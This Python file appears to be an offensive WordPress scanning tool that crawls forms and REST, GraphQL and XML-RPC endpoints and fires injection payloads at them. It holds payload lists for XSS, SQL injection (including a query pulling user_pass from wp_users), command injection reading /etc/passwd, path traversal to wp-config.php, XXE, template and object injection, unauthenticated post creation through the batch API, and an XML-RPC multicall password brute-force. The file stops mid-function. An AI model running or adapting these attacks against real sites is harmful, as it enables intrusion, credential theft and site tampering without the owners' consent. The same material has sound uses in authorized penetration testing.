#!/usr/bin/env python3
"""
WP-Recon-Pro v2.0: Active Input Testing & API Parameter Fuzzing
Based on latest HackerOne disclosed vulnerabilities (2026)
"""

import requests
import json
import re
import sys
import argparse
import concurrent.futures
import time
import urllib.parse
from urllib.parse import urljoin, urlparse, parse_qs, urlencode
from bs4 import BeautifulSoup
import warnings
warnings.filterwarnings('ignore')

class WPColors:
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'

class WPReconPro:
    def __init__(self, target, threads=10, timeout=10, proxy=None):
        self.target = target.rstrip('/')
        self.threads = threads
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}
        self.findings = []
        self.plugins_found = []
        self.themes_found = []
        self.users_found = []
        self.forms_found = []
        self.api_endpoints = []
        self.cookies = {}
        
    def log(self, msg, level="info"):
        colors = {
            "info": WPColors.OKBLUE,
            "success": WPColors.OKGREEN,
            "warning": WPColors.WARNING,
            "critical": WPColors.FAIL,
            "header": WPColors.HEADER
        }
        print(f"{colors.get(level, WPColors.OKBLUE)}[+] {msg}{WPColors.ENDC}")
        
    def add_finding(self, title, severity, details, evidence=""):
        self.findings.append({
            "title": title,
            "severity": severity,
            "details": details,
            "evidence": evidence
        })

    # ============================================================
    # ACTIVE INPUT TESTING MODULE
    # ============================================================
    
    def crawl_and_find_forms(self):
        """Crawl the site and find all forms for input testing"""
        self.log("Crawling for forms and input points...", "header")
        
        pages_to_crawl = [
            '/', '/wp-login.php', '/wp-admin/', '/contact/', '/about/',
            '/wp-comments-post.php', '/search/', '/register/', '/login/'
        ]
        
        for page in pages_to_crawl:
            try:
                url = f"{self.target}{page}"
                r = self.session.get(url, timeout=self.timeout, verify=False)
                soup = BeautifulSoup(r.text, 'html.parser')
                
                # Find all forms
                forms = soup.find_all('form')
                for form in forms:
                    action = form.get('action', url)
                    method = form.get('method', 'get').upper()
                    inputs = []
                    
                    for inp in form.find_all(['input', 'textarea', 'select']):
                        name = inp.get('name')
                        input_type = inp.get('type', 'text')
                        if name:
                            inputs.append({
                                'name': name,
                                'type': input_type,
                                'value': inp.get('value', '')
                            })
                    
                    if inputs:
                        self.forms_found.append({
                            'url': url,
                            'action': urljoin(url, action),
                            'method': method,
                            'inputs': inputs
                        })
                        self.log(f"Form found: {method} {action} ({len(inputs)} fields)", "info")
                        
            except Exception as e:
                pass
        
        self.log(f"Total forms found: {len(self.forms_found)}", "success")

    def test_form_inputs(self):
        """Actively test form inputs with malicious payloads"""
        self.log("Testing form inputs with malicious payloads...", "header")
        
        # XSS Payloads
        xss_payloads = [
            '<script>alert("XSS")</script>',
            '"><script>alert("XSS")</script>',
            "'><script>alert('XSS')</script>",
            '"><img src=x onerror=alert("XSS")>',
            '"><svg onload=alert("XSS")>',
            'javascript:alert("XSS")',
            '"><iframe src=javascript:alert("XSS")>',
            "'-alert(1)-'",
            '"><body onload=alert("XSS")>',
            '"><marquee onstart=alert("XSS")>',
        ]
        
        # SQL Injection Payloads
        sqli_payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "1' AND 1=1 --",
            "1' AND 1=2 --",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "1 AND 1=1",
            "1 AND 1=2",
            "1' OR SLEEP(5)--",
            "1' OR pg_sleep(5)--",
            "1; WAITFOR DELAY '0:0:5'--",
        ]
        
        # Command Injection Payloads
        cmdi_payloads = [
            '; ls -la',
            '| ls -la',
            '`ls -la`',
            '$(ls -la)',
            '; cat /etc/passwd',
            '| cat /etc/passwd',
            '&& whoami',
            '|| whoami',
            '; ping -c 5 127.0.0.1',
            '| ping -c 5 127.0.0.1',
        ]
        
        # Path Traversal Payloads
        traversal_payloads = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
            '....//....//....//etc/passwd',
            '..%2f..%2f..%2fetc%2fpasswd',
            '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
            '....//....//....//wp-config.php',
            '..%252f..%252f..%252fwp-config.php',
        ]
        
        # SSTI Payloads
        ssti_payloads = [
            '{{7*7}}',
            '${7*7}',
            '<%= 7*7 %>',
            '${{7*7}}',
            '{7*7}',
            '{{config}}',
            '{{self.__init__.__globals__}}',
        ]
        
        # NoSQL Injection
        nosql_payloads = [
            '{"$gt": ""}',
            '{"$ne": null}',
            '{"$exists": true}',
            '{"$regex": ".*"}',
            '{"$where": "this.password.length > 0"}',
        ]
        
        # XML/XXE Payloads
        xxe_payloads = [
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///wp-config.php">]><foo>&xxe;</foo>',
        ]
        
        # Template Injection (WordPress specific)
        template_payloads = [
            '[php]echo 7*7;[/php]',
            '{{7*7}}',
            '{php}echo 7*7;{/php}',
        ]
        
        all_payloads = {
            'XSS': xss_payloads,
            'SQLi': sqli_payloads,
            'CmdInjection': cmdi_payloads,
            'PathTraversal': traversal_payloads,
            'SSTI': ssti_payloads,
            'NoSQL': nosql_payloads,
            'XXE': xxe_payloads,
            'TemplateInjection': template_payloads
        }
        
        # Error patterns for detection
        sql_errors = [
            'You have an error in your SQL syntax',
            'Warning: mysql_',
            'Warning: mysqli_',
            'Warning: pg_',
            'Unclosed quotation mark',
            'quoted string not properly terminated',
            'SQLSTATE',
            'ODBC SQL Server Driver',
            'Microsoft SQL Native Client',
            'Oracle error',
            'PostgreSQL query failed',
            'WordPress database error',
            'wpdb',
        ]
        
        xxe_errors = [
            'XML Parsing Error',
            'no such file or directory',
            'failed to load external entity',
            'EntityRef',
            'xmlParseEntityRef',
        ]
        
        cmd_errors = [
            'sh: 1:',
            'bash:',
            'cmd.exe',
            'command not found',
            'is not recognized as an internal or external command',
        ]
        
        for form in self.forms_found:
            self.log(f"Testing form: {form['method']} {form['action']}", "info")
            
            for vuln_type, payloads in all_payloads.items():
                for payload in payloads:
                    data = {}
                    files = {}
                    
                    for inp in form['inputs']:
                        if inp['type'] in ['file', 'submit', 'button', 'image']:
                            continue
                        data[inp['name']] = payload
                    
                    if not data:
                        continue
                    
                    try:
                        start_time = time.time()
                        
                        if form['method'] == 'POST':
                            r = self.session.post(
                                form['action'], 
                                data=data, 
                                timeout=self.timeout, 
                                verify=False,
                                allow_redirects=False
                            )
                        else:
                            r = self.session.get(
                                form['action'], 
                                params=data, 
                                timeout=self.timeout, 
                                verify=False,
                                allow_redirects=False
                            )
                        
                        response_time = time.time() - start_time
                        response_text = r.text
                        
                        # Check for XSS reflection
                        if vuln_type == 'XSS' and payload in response_text:
                            # Check if it's actually reflected (not encoded)
                            if payload in response_text and '&lt;script&gt;' not in response_text:
                                self.add_finding(
                                    f"Reflected XSS in Form ({form['action']})",
                                    "High",
                                    f"Payload reflected without encoding: {payload[:50]}...",
                                    f"Field: {list(data.keys())[0]}\nResponse: {response_text[:300]}"
                                )
                                self.log(f"XSS found in {form['action']}", "critical")
                        
                        # Check for SQL errors
                        elif vuln_type == 'SQLi':
                            for error in sql_errors:
                                if error in response_text:
                                    self.add_finding(
                                        f"SQL Injection in Form ({form['action']})",
                                        "Critical",
                                        f"SQL error triggered with payload: {payload[:50]}...",
                                        f"Error: {error}\nPayload: {payload}"
                                    )
                                    self.log(f"SQLi found in {form['action']}", "critical")
                                    break
                            
                            # Time-based detection
                            if 'SLEEP' in payload or 'pg_sleep' in payload or 'WAITFOR' in payload:
                                if response_time > 4:
                                    self.add_finding(
                                        f"Time-Based SQL Injection ({form['action']})",
                                        "Critical",
                                        f"Response delayed {response_time:.2f}s with time payload",
                                        f"Payload: {payload}"
                                    )
                                    self.log(f"Time-based SQLi found!", "critical")
                        
                        # Check for command injection
                        elif vuln_type == 'CmdInjection':
                            for error in cmd_errors:
                                if error in response_text:
                                    self.add_finding(
                                        f"Command Injection ({form['action']})",
                                        "Critical",
                                        f"Command execution indicator: {error}",
                                        f"Payload: {payload}"
                                    )
                                    self.log(f"Command injection found!", "critical")
                                    break
                            
                            # Check for command output in response
                            if 'root:' in response_text or 'daemon:' in response_text:
                                self.add_finding(
                                    f"Command Injection - /etc/passwd leaked ({form['action']})",
                                    "Critical",
                                    "System file content returned in response",
                                    f"Payload: {payload}\nResponse: {response_text[:500]}"
                                )
                                self.log(f"Command injection - file read!", "critical")
                        
                        # Check for path traversal
                        elif vuln_type == 'PathTraversal':
                            if 'root:' in response_text or 'DB_PASSWORD' in response_text:
                                self.add_finding(
                                    f"Path Traversal ({form['action']})",
                                    "Critical",
                                    f"File content leaked with traversal payload",
                                    f"Payload: {payload}\nResponse: {response_text[:500]}"
                                )
                                self.log(f"Path traversal - file read!", "critical")
                        
                        # Check for SSTI
                        elif vuln_type == 'SSTI':
                            if '49' in response_text and '{{7*7}}' in payload:  # 7*7=49
                                self.add_finding(
                                    f"Server-Side Template Injection ({form['action']})",
                                    "Critical",
                                    "Template expression evaluated (7*7=49)",
                                    f"Payload: {payload}"
                                )
                                self.log(f"SSTI found!", "critical")
                        
                        # Check for XXE
                        elif vuln_type == 'XXE':
                            for error in xxe_errors:
                                if error in response_text:
                                    self.add_finding(
                                        f"XXE Vulnerability ({form['action']})",
                                        "Critical",
                                        f"XXE indicator: {error}",
                                        f"Payload: {payload[:100]}"
                                    )
                                    self.log(f"XXE found!", "critical")
                                    break
                            
                            if 'root:' in response_text:
                                self.add_finding(
                                    f"XXE - File Read ({form['action']})",
                                    "Critical",
                                    "External entity processed, file content leaked",
                                    f"Payload: {payload[:100]}"
                                )
                                self.log(f"XXE file read!", "critical")
                        
                    except requests.exceptions.Timeout:
                        if 'SLEEP' in payload or 'pg_sleep' in payload:
                            self.add_finding(
                                f"Time-Based SQL Injection (Timeout) ({form['action']})",
                                "Critical",
                                "Request timed out with time-based payload",
                                f"Payload: {payload}"
                            )
                            self.log(f"Time-based SQLi (timeout)!", "critical")
                    except Exception as e:
                        pass

    # ============================================================
    # API PARAMETER FUZZING MODULE
    # ============================================================
    
    def discover_api_endpoints(self):
        """Discover REST API and custom API endpoints"""
        self.log("Discovering API endpoints...", "header")
        
        # WordPress REST API routes
        api_routes = [
            '/wp-json/wp/v2/',
            '/wp-json/wp/v2/posts',
            '/wp-json/wp/v2/pages',
            '/wp-json/wp/v2/users',
            '/wp-json/wp/v2/media',
            '/wp-json/wp/v2/comments',
            '/wp-json/wp/v2/categories',
            '/wp-json/wp/v2/tags',
            '/wp-json/wp/v2/types',
            '/wp-json/wp/v2/taxonomies',
            '/wp-json/wp/v2/blocks',
            '/wp-json/wp/v2/block-types',
            '/wp-json/wp/v2/templates',
            '/wp-json/wp/v2/template-parts',
            '/wp-json/wp/v2/navigation',
            '/wp-json/wp/v2/settings',
            '/wp-json/wp/v2/plugins',
            '/wp-json/wp/v2/themes',
            '/wp-json/wp/v2/search',
            '/wp-json/wp/v2/block-renderer',
            '/wp-json/wp/v2/font-families',
            '/wp-json/wp/v2/font-collections',
            '/wp-json/wp/v2/global-styles',
            '/wp-json/wp/v2/widgets',
            '/wp-json/wp/v2/widget-types',
            '/wp-json/wp/v2/sidebars',
            '/wp-json/wp/v2/menu-items',
            '/wp-json/wp/v2/menus',
            '/wp-json/wp/v2/menu-locations',
            '/wp-json/wp/v2/pattern-directory',
            '/wp-json/wp/v2/url-details',
            '/wp-json/wp/v2/application-passwords',
            '/wp-json/wp/v2/batch',
            '/wp-json/wp/v2/batch/v1',
            
            # WooCommerce
            '/wp-json/wc/v3/',
            '/wp-json/wc/v3/products',
            '/wp-json/wc/v3/orders',
            '/wp-json/wc/v3/customers',
            '/wp-json/wc/v3/coupons',
            
            # Jetpack
            '/wp-json/jetpack/v4/',
            '/wp-json/jetpack/v4/settings',
            '/wp-json/jetpack/v4/site',
            
            # Elementor
            '/wp-json/elementor/v1/',
            '/wp-json/elementor/v1/site-editor',
            
            # Yoast
            '/wp-json/yoast/v1/',
            '/wp-json/yoast/v1/configurator',
            
            # Gravity Forms
            '/wp-json/gf/v2/',
            '/wp-json/gf/v2/forms',
            '/wp-json/gf/v2/entries',
            
            # Contact Form 7
            '/wp-json/contact-form-7/v1/',
            '/wp-json/contact-form-7/v1/contact-forms',
            
            # Custom common patterns
            '/wp-json/custom/v1/',
            '/wp-json/api/v1/',
            '/api/v1/',
            '/api/v2/',
            '/rest/v1/',
            '/rest/v2/',
        ]
        
        for route in api_routes:
            try:
                url = f"{self.target}{route}"
                r = self.session.get(url, timeout=self.timeout, verify=False)
                
                if r.status_code in [200, 201, 401, 403]:
                    self.api_endpoints.append({
                        'url': url,
                        'status': r.status_code,
                        'methods': []
                    })
                    self.log(f"API endpoint: {route} ({r.status_code})", "success")
                    
                    # If 200, try to parse available methods
                    if r.status_code == 200:
                        try:
                            data = r.json()
                            if isinstance(data, list) and len(data) > 0:
                                if isinstance(data[0], dict) and 'methods' in data[0]:
                                    self.api_endpoints[-1]['methods'] = data[0]['methods']
                        except:
                            pass
                            
            except Exception as e:
                pass
        
        self.log(f"Total API endpoints discovered: {len(self.api_endpoints)}", "success")

    def fuzz_api_parameters(self):
        """Fuzz API parameters with malicious payloads"""
        self.log("Fuzzing API parameters...", "header")
        
        # Parameter payloads for GET APIs
        fuzz_params = {
            'id': [
                "1' UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
                "1 AND 1=1",
                "1 AND 1=2",
                "1' OR '1'='1",
                "1' AND SLEEP(5)--",
                "../../../etc/passwd",
                "1 UNION SELECT user_login,user_pass FROM wp_users--",
            ],
            'page': ["1", "2", "999999", "-1", "0"],
            'per_page': ["1", "10", "100", "9999", "-1"],
            'orderby': [
                "date", "title", "id", "author", 
                "date'--", "date' UNION SELECT 1--",
                "(SELECT * FROM (SELECT(SLEEP(5)))a)",
            ],
            'order': ["asc", "desc", "ASC", "DESC", "asc'--"],
            'search': [
                '<script>alert(1)</script>',
                "' OR '1'='1",
                "../../../etc/passwd",
            ],
            'slug': [
                'test', 
                "test' UNION SELECT 1--",
                "../../../etc/passwd",
            ],
            'status': [
                'publish', 'draft', 'private', 'trash', 
                'publish\'--', 'draft\' OR \'1\'=\'1'
            ],
            'parent': [
                "0", "1", "-1", 
                "1 UNION SELECT 1,2,3--",
            ],
            'author': [
                "1", "2", "0", "-1",
                "1' UNION SELECT 1--",
            ],
            'filter': [
                '{"orderby":"date"}',
                '{"orderby":"date\'--"}',
                '{"where":"1=1"}',
            ],
            'include': ["1,2,3", "1'--", "1 UNION SELECT 1--"],
            'exclude': ["1,2,3", "1'--"],
            'context': ["view", "edit", "embed", "edit'--"],
            '_fields': ["id,title", "*", "id,title'--"],
            '_embed': ["1", "true", "author", "1'--"],
        }
        
        # Test each discovered endpoint
        for endpoint in self.api_endpoints:
            url = endpoint['url']
            
            # Test GET parameters
            for param_name, payloads in fuzz_params.items():
                for payload in payloads:
                    try:
                        test_url = f"{url}?{param_name}={urllib.parse.quote(payload)}"
                        start_time = time.time()
                        r = self.session.get(test_url, timeout=self.timeout, verify=False)
                        response_time = time.time() - start_time
                        
                        # Check for SQL errors
                        sql_errors = [
                            'WordPress database error',
                            'You have an error in your SQL syntax',
                            'Unknown column',
                            'wp_posts',
                            'wp_options',
                            'wp_users',
                        ]
                        for error in sql_errors:
                            if error in r.text:
                                self.add_finding(
                                    f"SQL Injection in API Parameter ({url})",
                                    "Critical",
                                    f"Parameter '{param_name}' triggered SQL error",
                                    f"Payload: {payload}\nError: {error}"
                                )
                                self.log(f"SQLi in API param '{param_name}': {payload[:30]}", "critical")
                                break
                        
                        # Check for XSS reflection
                        if '<script>' in payload and payload in r.text:
                            self.add_finding(
                                f"Reflected XSS in API Parameter ({url})",
                                "High",
                                f"Parameter '{param_name}' reflects XSS payload",
                                f"Payload: {payload}"
                            )
                            self.log(f"XSS in API param '{param_name}'", "critical")
                        
                        # Check for path traversal
                        if '../../../' in payload and ('root:' in r.text or 'DB_PASSWORD' in r.text):
                            self.add_finding(
                                f"Path Traversal in API Parameter ({url})",
                                "Critical",
                                f"Parameter '{param_name}' allows file reading",
                                f"Payload: {payload}\nResponse: {r.text[:300]}"
                            )
                            self.log(f"Path traversal in API param!", "critical")
                        
                        # Check for time-based SQLi
                        if 'SLEEP' in payload and response_time > 4:
                            self.add_finding(
                                f"Time-Based SQL Injection in API ({url})",
                                "Critical",
                                f"Parameter '{param_name}' caused {response_time:.2f}s delay",
                                f"Payload: {payload}"
                            )
                            self.log(f"Time-based SQLi in API!", "critical")
                        
                        # Check for unauthorized data access
                        if r.status_code == 200:
                            try:
                                data = r.json()
                                if isinstance(data, list) and len(data) > 0:
                                    # Check if we got more data than expected
                                    if param_name == 'per_page' and payload == '9999' and len(data) > 100:
                                        self.add_finding(
                                            f"API Mass Data Extraction ({url})",
                                            "Medium",
                                            f"Parameter '{param_name}={payload}' returned {len(data)} records",
                                            f"Consider rate limiting or pagination restrictions"
                                        )
                            except:
                                pass
                                
                    except requests.exceptions.Timeout:
                        if 'SLEEP' in payload:
                            self.add_finding(
                                f"Time-Based SQL Injection (Timeout) in API ({url})",
                                "Critical",
                                f"Parameter '{param_name}' caused timeout",
                                f"Payload: {payload}"
                            )
                            self.log(f"Time-based SQLi timeout in API!", "critical")
                    except Exception as e:
                        pass
            
            # Test POST/PUT body parameters
            post_endpoints = [e for e in self.api_endpoints if any(m in ['POST', 'PUT', 'PATCH'] for m in e.get('methods', []))]
            
            for post_ep in post_endpoints:
                post_url = post_ep['url']
                
                # Test JSON body injection
                json_payloads = [
                    {"title": "<script>alert(1)</script>"},
                    {"title": "' OR '1'='1"},
                    {"title": "../../../etc/passwd"},
                    {"content": "{{7*7}}"},
                    {"meta": {"key": "' OR '1'='1"}},
                    {"status": "private'--"},
                ]
                
                for payload in json_payloads:
                    try:
                        r = self.session.post(
                            post_url, 
                            json=payload, 
                            timeout=self.timeout, 
                            verify=False
                        )
                        
                        # Check for XSS in response
                        if '<script>' in str(payload) and any(v in r.text for v in payload.values()):
                            self.add_finding(
                                f"Stored/Persistent XSS via API POST ({post_url})",
                                "Critical",
                                f"Payload stored and reflected: {json.dumps(payload)}",
                                f"Response: {r.text[:300]}"
                            )
                            self.log(f"Stored XSS via API POST!", "critical")
                        
                        # Check for SQL errors
                        for error in sql_errors:
                            if error in r.text:
                                self.add_finding(
                                    f"SQL Injection in API POST Body ({post_url})",
                                    "Critical",
                                    f"JSON payload triggered SQL error",
                                    f"Payload: {json.dumps(payload)}\nError: {error}"
                                )
                                self.log(f"SQLi in API POST body!", "critical")
                                break
                                
                    except Exception as e:
                        pass

    def test_rest_api_batch(self):
        """Test the batch API endpoint for unauthorized access"""
        self.log("Testing REST API batch endpoint...", "header")
        
        batch_endpoints = [
            f"{self.target}/wp-json/wp/v2/batch",
            f"{self.target}/wp-json/batch/v1",
        ]
        
        for batch_url in batch_endpoints:
            try:
                # Test 1: Check if endpoint exists
                r = self.session.get(batch_url, timeout=self.timeout, verify=False)
                if r.status_code == 200:
                    self.log(f"Batch API accessible: {batch_url}", "success")
                    
                    # Test 2: Try unauthenticated batch request
                    batch_payload = {
                        "requests": [
                            {"method": "GET", "path": "/wp/v2/users?per_page=100"},
                            {"method": "GET", "path": "/wp/v2/settings"},
                            {"method": "GET", "path": "/wp/v2/plugins"},
                        ]
                    }
                    
                    r2 = self.session.post(
                        batch_url,
                        json=batch_payload,
                        timeout=self.timeout,
                        verify=False
                    )
                    
                    if r2.status_code == 200:
                        data = r2.json()
                        self.add_finding(
                            "Unauthenticated REST API Batch Access",
                            "Critical",
                            "Batch endpoint allows unauthenticated multi-request execution",
                            f"Response: {json.dumps(data, indent=2)[:500]}"
                        )
                        self.log("CRITICAL: Unauthenticated batch API!", "critical")
                    
                    # Test 3: Try batch with POST (create content)
                    batch_post = {
                        "requests": [
                            {
                                "method": "POST",
                                "path": "/wp/v2/posts",
                                "body": {"title": "Test Post", "content": "Test", "status": "publish"}
                            }
                        ]
                    }
                    
                    r3 = self.session.post(
                        batch_url,
                        json=batch_post,
                        timeout=self.timeout,
                        verify=False
                    )
                    
                    if r3.status_code in [200, 201]:
                        self.add_finding(
                            "Unauthenticated Content Creation via Batch API",
                            "Critical",
                            "Batch API allows unauthenticated post creation",
                            f"Response: {r3.text[:300]}"
                        )
                        self.log("CRITICAL: Content creation via batch!", "critical")
                        
            except Exception as e:
                pass

    def test_graphql_endpoint(self):
        """Test for GraphQL endpoints (common in headless WordPress)"""
        self.log("Testing for GraphQL endpoints...", "header")
        
        graphql_endpoints = [
            '/graphql',
            '/wp-graphql',
            '/wp-json/graphql',
            '/index.php?graphql',
        ]
        
        introspection_query = '''
        query IntrospectionQuery {
          __schema {
            queryType { name }
            mutationType { name }
            types {
              name
              kind
              description
              fields {
                name
                description
                type { name }
              }
            }
          }
        }
        '''
        
        for endpoint in graphql_endpoints:
            try:
                url = f"{self.target}{endpoint}"
                r = self.session.post(
                    url,
                    json={'query': introspection_query},
                    timeout=self.timeout,
                    verify=False
                )
                
                if r.status_code == 200 and '__schema' in r.text:
                    self.add_finding(
                        "GraphQL Introspection Enabled",
                        "High",
                        f"GraphQL endpoint at {endpoint} exposes full schema",
                        f"Endpoint: {url}\nResponse: {r.text[:500]}"
                    )
                    self.log(f"GraphQL introspection enabled: {endpoint}", "critical")
                    
                    # Test for SQL injection via GraphQL
                    malicious_query = '''
                    query {
                      posts(where: {search: "' OR '1'='1"}) {
                        edges {
                          node {
                            id
                            title
                          }
                        }
                      }
                    }
                    '''
                    
                    r2 = self.session.post(
                        url,
                        json={'query': malicious_query},
                        timeout=self.timeout,
                        verify=False
                    )
                    
                    if 'database error' in r2.text.lower() or 'sql' in r2.text.lower():
                        self.add_finding(
                            "GraphQL SQL Injection",
                            "Critical",
                            "GraphQL query parameter vulnerable to SQL injection",
                            f"Query: {malicious_query[:100]}"
                        )
                        self.log("GraphQL SQLi found!", "critical")
                        
            except Exception as e:
                pass

    # ============================================================
    # COOKIE & HEADER INJECTION TESTING
    # ============================================================
    
    def test_cookie_injection(self):
        """Test for insecure deserialization and cookie tampering"""
        self.log("Testing cookie-based vulnerabilities...", "header")
        
        # WordPress cookie structure: wordpress_logged_in_*, wordpress_*
        test_cookies = {
            # Test for PHP object injection
            'wordpress_test_cookie': 'O:8:"stdClass":1:{s:4:"test";s:4:"test";}',
            
            # Test for path traversal in cookie
            'wordpress_test_cookie': '../../../etc/passwd',
            
            # Test for XSS in cookie
            'wordpress_test_cookie': '<script>alert(1)</script>',
            
            # Test for SQL injection in cookie
            'wordpress_test_cookie': "' OR '1'='1",
        }
        
        for cookie_name, cookie_value in test_cookies.items():
            try:
                self.session.cookies.set(cookie_name, cookie_value)
                r = self.session.get(self.target, timeout=self.timeout, verify=False)
                
                # Check for errors
                if 'unserialize' in r.text.lower() or 'serialization' in r.text.lower():
                    self.add_finding(
                        "Insecure Deserialization via Cookie",
                        "Critical",
                        f"Cookie '{cookie_name}' triggered deserialization error",
                        f"Value: {cookie_value}\nResponse: {r.text[:300]}"
                    )
                    self.log("Cookie deserialization vulnerability!", "critical")
                
                if cookie_value in r.text and '<script>' in cookie_value:
                    self.add_finding(
                        "XSS via Cookie Value",
                        "High",
                        f"Cookie value reflected without sanitization",
                        f"Cookie: {cookie_name}={cookie_value}"
                    )
                    self.log("XSS via cookie!", "critical")
                    
            except Exception as e:
                pass
            finally:
                # Clear test cookies
                self.session.cookies.clear()

    # ============================================================
    # XML-RPC TESTING
    # ============================================================
    
    def test_xmlrpc_methods(self):
        """Test XML-RPC for dangerous methods"""
        self.log("Testing XML-RPC methods...", "header")
        
        xmlrpc_url = f"{self.target}/xmlrpc.php"
        
        # List available methods
        list_methods_payload = '''<?xml version="1.0"?>
        <methodCall>
        <methodName>system.listMethods</methodName>
        </methodCall>'''
        
        try:
            r = self.session.post(
                xmlrpc_url,
                data=list_methods_payload,
                headers={'Content-Type': 'text/xml'},
                timeout=self.timeout,
                verify=False
            )
            
            if r.status_code == 200:
                methods = re.findall(r'<string>(.*?)</string>', r.text)
                dangerous_methods = [
                    'wp.getUsersBlogs',
                    'wp.getAuthors',
                    'wp.getCategories',
                    'wp.getTags',
                    'wp.getPages',
                    'wp.getPageList',
                    'wp.getComments',
                    'wp.getCommentCount',
                    'wp.getCommentStatusList',
                    'wp.getPageStatusList',
                    'wp.getPostStatusList',
                    'wp.getPageTemplates',
                    'wp.getOptions',
                    'wp.setOptions',
                    'wp.getMediaLibrary',
                    'wp.getMediaItem',
                    'wp.uploadFile',
                    'metaWeblog.getUsersBlogs',
                    'metaWeblog.getCategories',
                    'metaWeblog.newPost',
                    'metaWeblog.editPost',
                    'metaWeblog.getPost',
                    'metaWeblog.getRecentPosts',
                    'metaWeblog.newMediaObject',
                    'mt.getCategoryList',
                    'mt.getPostCategories',
                    'mt.setPostCategories',
                    'mt.supportedMethods',
                    'mt.supportedTextFilters',
                    'demo.sayHello',
                    'demo.addTwoNumbers',
                    'pingback.ping',
                    'pingback.extensions.getPingbacks',
                ]
                
                found_dangerous = [m for m in methods if m in dangerous_methods]
                
                if found_dangerous:
                    self.add_finding(
                        "XML-RPC Dangerous Methods Enabled",
                        "High",
                        f"Found {len(found_dangerous)} potentially dangerous XML-RPC methods",
                        f"Methods: {', '.join(found_dangerous[:10])}"
                    )
                    self.log(f"XML-RPC dangerous methods: {found_dangerous[:5]}", "warning")
                
                # Test for brute force via multicall
                multicall_payload = '''<?xml version="1.0"?>
                <methodCall>
                <methodName>system.multicall</methodName>
                <params>
                <param>
                <value>
                <array>
                <data>'''
                
                # Add multiple login attempts
                for i in range(10):
                    multicall_payload += f'''
                    <value>
                    <struct>
                    <member>
                    <name>methodName</name>
                    <value><string>wp.getUsersBlogs</string></value>
                    </member>
                    <member>
                    <name>params</name>
                    <value>
                    <array>
                    <data>
                    <value><array><data>
                    <value><string>admin</string></value>
                    <value><string>password{i}</string></value>
                    </data></array></value>
                    </data>
                    </array>
                    </value>
                    </member>
                    </struct>
                    </value>'''
                
                multicall_payload += '''
                </data>
                </array>
                </value>
                </param>
                </params>
                </methodCall>'''
                
                r2 = self.session.post(
                    xmlrpc_url,
                    data=multicall_payload,
                    headers={'Content-Type': 'text/xml'},
                    timeout=self.timeout,
                    verify=False
                )
                
                if 'system.multicall' in r2.text or 'faultCode' in r2.text:
                    self.add_finding(
                        "XML-RPC Multicall Brute Force Possible",
                        "High",
                        "system.multicall allows multiple login attempts in single request",
                        "Can be used to bypass rate limiting"
                    )
                    self.log("XML-RPC multicall brute force possible", "warning")
                    
        except Exception as e:
            pass

    # ============================================================
    # WORDPRESS CORE DETECTION (from v1.0)
    # ============================================================
    def detect_wp_version(self):
        self.log("Detecting WordPress version...", "header")
        try:
            r = self.session.get(self.target, timeout=self.timeout, verify=False)
            match = re.search(r'<meta name="generator" content="WordPress (\d+\.\d+\.\d+)"', r.text)
            if match:
                version = match.group(1)
                self.log(f"WordPress version: {version}", "success")
                self.add_finding("WordPress Version", "Info", f"Version {version}", "")
                return version
        except: pass
        return None

    # ============================================================
    # USER ENUMERATION (from v1.0)
    # ============================================================
    def enumerate_users(self):
        self.log("Enumerating users...", "header")
        try:
            r = self.session.get(f"{self.target}/wp-json/wp/v2/users?per_page=100", timeout=self.timeout, verify=False)
            if r.status_code == 200:
                users = r.json()
                for user in users:
                    self.users_found.append({
                        "id": user.get('id'),
                        "name": user.get('name'),
                        "slug": user.get('slug')
                    })
                self.log(f"Found {len(users)} users via REST API", "success")
                self.add_finding("User Enumeration", "Medium", f"Found {len(users)} users", str([u['slug'] for u in users]))
        except: pass

    # ============================================================
    # PLUGIN/THEME ENUMERATION (from v1.0)
    # ============================================================
    def enumerate_plugins(self):
        self.log("Enumerating plugins...", "header")
        common_plugins = [
            'gravitysmtp', 'gravityforms', 'wordfence', 'jetpack', 'woocommerce',
            'elementor', 'yoast-seo', 'contact-form-7', 'akismet', 'wp-super-cache',
            'w3-total-cache', 'litespeed-cache', 'wp-rocket', 'all-in-one-seo-pack',
            'updraftplus', 'wordpress-seo', 'wp-statistics', 'mailchimp-for-wp',
            'advanced-custom-fields', 'acf-extended', 'the-events-calendar',
            'king-addons-for-elementor', 'custom-css-js-php', 'any-post-slider',
            'add-custom-fields-to-media', 'avada-builder', 'chaty-pro',
            'debugmaster-pro', 'wp-antymalwary-bot', 'ultra-seo-processor',
            'wp-bot-protect', 'solid-security', 'sucuri-scanner',
            'really-simple-ssl', 'wpforms', 'ninja-forms', 'formidable',
            'wp-mail-smtp', 'post-smtp', 'fluent-smtp', 'easy-wp-smtp',
            'wp-google-maps', 'tablepress', 'wp-pagenavi', 'regenerate-thumbnails',
            'tinymce-advanced', 'classic-editor', 'disable-comments',
            'redirection', 'simple-301-redirects', 'all-in-one-wp-migration',
            'duplicator', 'backupbuddy', 'vaultpress', 'blogvault',
            'wpvivid-backuprestore', 'boldgrid-backup', 'backwpup',
        ]
        
        def check_plugin(plugin):
            try:
                r = self.session.get(f"{self.target}/wp-content/plugins/{plugin}/readme.txt", timeout=self.timeout, verify=False)
                if r.status_code == 200:
                    version_match = re.search(r'Stable tag: ([\d.]+)', r.text)
                    version = version_match.group(1) if version_match else "Unknown"
                    self.plugins_found.append({"name": plugin, "version": version})
                    self.log(f"Plugin: {plugin} v{version}", "success")
            except: pass
        
